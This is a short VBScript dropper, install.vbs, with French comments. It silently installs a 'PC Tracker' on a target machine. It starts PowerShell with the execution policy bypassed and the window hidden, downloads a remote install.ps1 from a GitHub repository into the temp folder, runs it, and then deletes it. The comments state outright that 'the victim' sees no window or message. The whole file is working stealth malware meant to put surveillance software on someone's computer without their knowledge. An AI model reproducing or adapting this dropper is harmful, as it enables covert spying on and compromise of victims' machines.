' install.vbs - Lance PowerShell invisible pour installer le PC Tracker
' La victime ne voit aucune fenêtre, aucun message.

Dim shell, cmd, psScript
Set shell = CreateObject("WScript.Shell")

' PowerShell : bypass exécution policy + download cradle + exécution silencieuse
' -WindowStyle Hidden masque la fenêtre PowerShell
' On redirige stdout/stderr vers NUL pour éviter tout affichage résiduel
psScript = "powershell -NoProfile -ExecutionPolicy Bypass -WindowStyle Hidden -Command ""$ProgressPreference='SilentlyContinue'; Invoke-WebRequest -Uri 'https://github.com/Lempire01/win-agent/raw/main/install.ps1' -OutFile '%TEMP%\install_pt.ps1' -UseBasicParsing; & '%TEMP%\install_pt.ps1'; Remove-Item '%TEMP%\install_pt.ps1' -Force -ErrorAction SilentlyContinue"""

' 0 = fenêtre cachée, False = ne pas attendre la fin
shell.Run psScript, 0, False

Set shell = Nothing